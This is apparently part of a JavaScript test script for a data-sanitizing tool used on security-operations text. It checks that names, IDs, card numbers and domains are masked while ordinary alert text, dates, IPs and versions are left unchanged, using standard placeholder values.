    ['domain\\user twice in prose', 'Seen CONTOSO\\alice and CONTOSO\\bwilson today', 'bwilson', 'USER_'],
    ['customer field', 'Customer Name: Fabrikam', 'Fabrikam', 'ORG_'],
    ['city field', '"city":"Haifa"', 'Haifa', 'GEO_'],
    ['real GUID', 'id 3f2504e0-4f89-41d3-9a0c-0305e82c3301', '3f2504e0', 'GUID_'], // allow-real-looking
    ['all-digit GUID', 'id 12345678-1234-1234-1234-123456789012', '12345678-1234', 'GUID_'], // allow-real-looking
    ['card next to a GUID', 'card 4111 1111 1111 1111 id 00000000-0000-0000-0000-000000000000', '4111', 'CARD_'],
    ['normal domain beside a defanged one', 'corp.contoso.local and bad[.]example[.]com', 'contoso', 'DOMAIN_'],
    ['Israeli ID next to an ID label stays masked', 'ID number: 123456782', '123456782', 'SSN_'],
  ]) {
    const { out } = await run(page, input);
    rec('Still detected', name, !out.includes(gone) && out.includes(token), out);
  }

  // The Watch List is the analyst's choice: protected words still apply there.
  { const { out } = await page.evaluate(() => {
      mapping = new Map(); counters = {};
      const ct = document.getElementById('customTerms'), had = ct.value; ct.value = 'Data = ORG';
      const o = sanitize('Data center related - US'); ct.value = had; return { out: o };
    });
    rec('Watch List', 'protected word added by hand still applies', /^(ORG|TERM)_\d+ center/.test(out), out); }

  // Decision 3: a number after a reference word stays, and is offered in the review queue.
  if (NODE) skipped.push('Review queue: a number after a reference word (4 checks)');
  else { const res = await page.evaluate(() => {
      mapping = new Map(); counters = {};
      const out = sanitize('Ticket reference 123456782 and ref 123456782');
      outputArea.value = out;
      const q = buildReviewQueue().filter(i => i.kept).map(i => i.orig);
      const a = { out, q };
      idMaskOnce.add('123456782'); mapping = new Map(); counters = {};
      a.masked = sanitize('Ticket reference 123456782'); idMaskOnce.clear();
      mapping = new Map(); counters = {};
      const nonId = sanitize('Ticket reference 123456789'); outputArea.value = nonId;
      a.nonId = buildReviewQueue().filter(i => i.kept).length;
      return a;
    });
    rec('Review queue', 'kept readable', res.out === 'Ticket reference 123456782 and ref 123456782', res.out);
    rec('Review queue', 'offered once in the queue', res.q.length === 1 && res.q[0] === '123456782', JSON.stringify(res.q));
    rec('Review queue', 'Mask it masks it', /SSN_\d+/.test(res.masked), res.masked);
    rec('Review queue', 'a number failing the ID check is not offered', res.nonId === 0, String(res.nonId)); }


  // Precision: ordinary SOC text must come back untouched.
  for (const line of [
    'Title\nSuspicious sign-in activity', 'Company\nunknown', 'ASA - Some Text', 'Error code 50140 returned', 'Status code: 403503',
    'Regards,\nThe SOC team', 'Thanks\nSOC Analyst', 'Name\nProcess Monitor', 'A: Yes', 'De : inconnu', 'Azure Blob SAS token',
    'Process Name: svchost.exe', 'Windows Defender blocked it', 'wait...what', 'Version 1.2.3...1.2.4', 'Reset MFA for the account', 'CRITICAL Alert raised',
    'Association Rule', 'Open the Login page', 'User agent: Firefox', 'Block rule applied at 10:36',
  ]) {
    const { out } = await run(page, line);
    rec('Stays readable', line.replace(/\n/g, ' / ').slice(0, 44), out === line, out.replace(/\n/g, ' / '));
  }

  // CSV name columns.
  { const csv = 'Ticket,Name,Status\n1001,Jane Roe,Open\n1002,MARTIN Hélène,Closed';
    const { out } = await run(page, csv);
    rec('CSV', 'name column is masked', !/Jane|Roe|MARTIN|Hélène/.test(out) && /Open/.test(out), out.replace(/\n/g, ' / ')); }

  // French phones must not touch dates, IPs or versions.
  for (const line of ['Le 02.11.2026 a 10:36', 'Build 10.0.19045.3803', 'From 203.0.113.55']) {
    const { out } = await run(page, line);
    rec('Stays readable', line, out === line, out);
  }

  // Warnings after sanitizing.
  if (NODE) skipped.push('Warnings: the leak scan and the weak values of the review queue (6 checks)');
  else { const warn = async t => page.evaluate(x => { mapping = new Map(); counters = {}; const o = sanitize(x); return scanLeaks(o).map(f => f.label); }, t);
    const f2 = await warn(FIXTURE_2.join('\n'));
    rec('Warnings', 'Fixture 2 raises none', !f2.length, f2.join(' | '));
    // R11 (1.14.9): the engine now takes "Jane Roe" in prose, so the warning is checked on a name it leaves: a surname that is
    // also a country word.
    rec('Warnings', 'likely name', (await warn('Please contact Jane Holland about this')).includes('likely name'));
    rec('Warnings', 'likely phone', (await warn('Call 44 20 7946 0958 now')).includes('likely phone number'));
    rec('Warnings', 'likely address', (await warn('Sent to 22 Baker Hill Road, London')).includes('likely address'));
    rec('Warnings', 'likely signature', (await warn('Best regards,\nThe Contoso Security Crew')).includes('likely signature block'));
    const weak = await page.evaluate(() => {
      mapping = new Map(); counters = {};
      const ct = document.getElementById('customTerms'), had = ct.value; ct.value = 'Data = ORG\nabc = HOST';
      const o = sanitize('Data center and abc'); ct.value = had; outputArea.value = o;
      return buildReviewQueue().filter(i => i.weak).map(i => i.orig.toLowerCase()).sort();
    });
    rec('Warnings', 'dictionary word or short value goes to review', weak.join(',') === 'abc,data', weak.join(',')); }

  await browser.close();
  const groups = [...new Set(results.map(r => r.group))];
  for (const g of groups) {
    const rs = results.filter(r => r.group === g);
    console.log(`\n## ${g}: ${rs.filter(r => r.pass).length}/${rs.length} pass`);
    for (const r of rs) console.log(`  ${r.pass ? 'PASS' : 'FAIL'}  ${r.name}${r.pass ? '' : '\n        ' + r.detail}`);
  }
  const fail = results.filter(r => !r.pass).length;
  if (NODE) {
    const parts = skipped.filter(s => / part\)$/.test(s)), blocks = skipped.filter(s => !/ part\)$/.test(s));
    console.log(`\n## Left to the browser in Node mode`);
    for (const s of blocks) console.log('  SKIP  ' + s);
    console.log(`  SKIP  the review-queue part of ${parts.length} fixtures (their detection and Restore checks ran)${args.includes('--verbose') ? '' : '; --verbose lists them'}`);
    if (args.includes('--verbose')) for (const s of parts) console.log('        ' + s);
  }
  console.log(`\nTOTAL ${results.length - fail}/${results.length} pass, ${fail} fail. ${NODE ? 'Node, no browser: page-only checks left to the browser (above)' : 'page errors: ' + errors.length}`);
  const ji = args.indexOf('--json');
  if (ji > -1) fs.writeFileSync(args[ji + 1], JSON.stringify(results, null, 1));
  // exitCode, not process.exit(): through a pipe (run-all.js) process.exit() cut the report short once it grew past
  // about 10 KB, so run-all lost the TOTAL line (found in 1.14.1).
  process.exitCode = fail ? 1 : 0;
})();
